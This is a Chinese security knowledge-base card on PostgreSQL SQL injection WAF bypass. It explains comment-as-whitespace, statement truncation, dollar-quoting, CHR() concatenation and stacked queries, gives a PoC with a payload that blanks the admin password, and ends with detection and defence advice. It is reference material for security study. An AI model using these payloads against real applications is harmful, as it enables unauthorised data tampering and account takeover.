---
id: web-generic-sqli-postgresql-syntax-waf-bypass
title: PostgreSQL SQL 注入语法与 WAF 绕过：/**/ 分隔、; -- - 截断、美元引用/CHR 拼接绕引号与堆叠查询
type: scenario
domain: web
path: web/generic/sqli
technique: postgresql-sqli-syntax-waf-bypass
tags:
- sqli
- postgresql
- waf-bypass
- whitespace
- comment
- dollar-quote
- chr
- stacked-query
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:13:56+08:00'
  notes: 已对照原文全文核对：/**/ 当空白、; -- - 截断、$$/$tag$ 美元引用与不可混用限制、CHR()|| 拼接、堆叠 UPDATE 改密码及哈希说明均一致；原文声明仅在 PostgreSQL 12.2 测试，属环境版本，affected_versions 留空正确。psql 元命令 \g 写文件因普通 Web 驱动不解析且原文未验证，未建卡合理。dedup 与 postgres-waf-comment-quote-bypass（order/*"*/by、union/*"*/select+JSON Unicode）、stacked-query-statement-chaining（通用 mysqli multi_query）均为 related 非同链。未在本机复现。
url: /docs/web/generic/sqli/web-generic-sqli-postgresql-syntax-waf-bypass/
draft: false
kb_aliases:
- PostgreSQL 注入绕过
- 美元引用注入
- $$ 字符串绕过
- $tag$ 引用
- CHR 拼接字符串
- 堆叠查询改密码
- 注释代替空格
---

# 一句话结论

PostgreSQL 注入遇到 WAF 过滤空格、引号或关键字时有多套等价语法：用 `/**/` 充当空白（`SELECT/**/1`）、用 `; -- -` 注释掉尾随数据、用美元引用 `$$test$$` 或带标签的 `$quote$test$quote$` 代替单引号字符串、用 `CHR(65)||CHR(66)…` 拼接任意字符串；若数据库访问层允许多语句，还可直接堆叠 `'; UPDATE users SET password='' WHERE name='admin'; -- -` 改写数据。

# 原理

- **注释当分隔符**：PostgreSQL 的词法分析把 `/**/` 视为注释，效果等同空白分隔符，因此 `SELECT/**/1;` 与 `SELECT 1;` 等价；当 WAF 只拦空格（`%20`、`+`）时可以直接替换。
- **尾随数据截断**：`; -- -` 结束当前语句并用行注释吞掉原查询剩余部分，例如 `SELECT 'admin' OR 1=1; -- -' FROM users;` 会被数据库理解为 `SELECT 'admin' OR 1=1;`。
- **美元引用**：PostgreSQL 支持美元引用的字符串常量，`$$test$$` 与 `'test'` 等价；若连续的 `$$` 被 WAF 拦截，可用标签形式 `$quote$test$quote$`（标签名放在两个 `$` 之间）。注意美元引用和单引号不能混用：注入点若位于应用已经用 `'` 打开的字符串内部，不能中途换用 `$$`（`SELECT 'test$$;` 无效）。
- **CHR 拼接**：`CHR()` 返回指定 ASCII 码的字符，`||` 是字符串连接，`SELECT CHR(65)||CHR(66)||…;` 可拼出任意字符串，完全不出现引号；常用于引号被过滤或需要隐藏关键字时。
- **堆叠查询**：部分驱动/中间件允许一次调用执行多条以 `;` 分隔的语句，注入 `'; UPDATE users SET password='' WHERE name='admin'; -- -` 即可执行任意 SQL 且无需回显。注意：如果应用登录时对密码做哈希比对，把数据库中管理员密码置空并不能直接登录（需要写入应用可识别的哈希或改其他可影响认证的字段）。
- **为什么可行**：这些都是 PostgreSQL 语法层面的等价写法，WAF 若只做字面/单字符黑名单（拦空格或单引号），不会理解 `/**/`、美元引用、`CHR()` 与多语句的语义等价性。

# 触发条件

- 目标为 PostgreSQL（原文在 12.2 上验证）；注入值进入 SQL 文本且未参数化。
- WAF/黑名单只覆盖空格、单引号或部分关键字，未做语法归一化。
- 堆叠查询需数据库驱动/中间件允许一次执行多条语句，且连接账号有对应 DML 权限；否则该变体不成立。
- 美元引用要求注入点不处于应用已打开的单引号字符串内部。

# 利用步骤

1. 指纹确认 PostgreSQL（版本函数/系统视图），判断空格与引号是否被过滤。
2. 空格被拦时用 `/**/` 替换；需要截断原语句尾部时加 `; -- -`。
3. 单引号被拦时改用 `$$字符串$$` 或 `$tag$字符串$tag$`；若 `$$` 也被拦就换标签名；仍不行则用 `CHR(n)||CHR(n)…` 拼接。
4. 确认多语句是否可用：先发 `'; SELECT pg_sleep(5); -- -` 观察时延；可用时用 UPDATE/INSERT 等语句改写数据或配合数据库文件/命令函数进一步利用。
5. 需要写字符串到其他位置时，把关键字与字面量都用 CHR 拼接或美元引用重新构造，避开 WAF 关键字。

# PoC

```sql
-- 注释代替空格
SELECT/**/1;

-- 截断尾随数据
SELECT 'admin' OR 1=1; -- -' FROM users;

-- 美元引用（含标签形式）
SELECT $$test$$;
SELECT $quote$test$quote$;

-- CHR 拼接字符串
SELECT CHR(65)||CHR(66)||CHR(67)||CHR(68)||CHR(69)||CHR(70)||CHR(71)||CHR(72); -- 'ABCDEFGH'

-- 堆叠查询改写管理员密码（无回显；哈希比对场景需改写入可登录的值）
'; UPDATE users SET password = '' WHERE name = 'admin'; -- -
```

# 变体与关联

- 同族绕过：[[web-generic-sqli-mysql-union-syntax-mutation-bypass]]（MySQL 语法变形）、[[web-generic-sqli-oracle-safedog-whitespace-chr-chunked-bypass]]（空白/CHR 绕过与分块传输）。
- 堆叠后的深入利用：[[web-generic-sqli-postgres-copy-to-program-rce]]（COPY ... TO/FROM PROGRAM 命令执行）、[[web-generic-sqli-postgresql-lo-import-file-read-write]]（大对象读写文件）、[[web-generic-sqli-js-hidden-endpoint-getallorglist-postgres-stacked]]（实战堆叠注入发现过程）。
- 提取技巧衔接：[[web-generic-sqli-postgresql-clause-blind-extraction]]（不能堆叠时按子句做布尔/时间盲注）。
- 变体：空格也可用换行/制表符/`%09` 等其它空白字符；美元引用标签可任意命名；CHR 可用 `chr(65)` 大小写/其它编码函数（如 `convert_from`）替代。
- 边界：强制参数化、WAF 做词法/语义归一化、驱动禁用多语句或账号只读时，对应变体失效。

# 检测与防御

- 检测：请求参数中出现 `/**/`、`$tag$`、`$$`、`CHR(` 拼接、连续 `;` 与 `--` 组合，以及同一参数内多条 SQL 语句特征。
- 修复：全部使用参数化查询/预编译，禁止拼接；驱动关闭多语句执行；数据库账号最小权限（只读接口不授予 UPDATE/INSERT）。
- 加固：WAF 先做注释/空白归一化、美元引用与 CHR 解码，再做 SQL 语法级检测；开启数据库审计，监控非业务 SQL 形态（UPDATE 管理表、pg_sleep 等）。
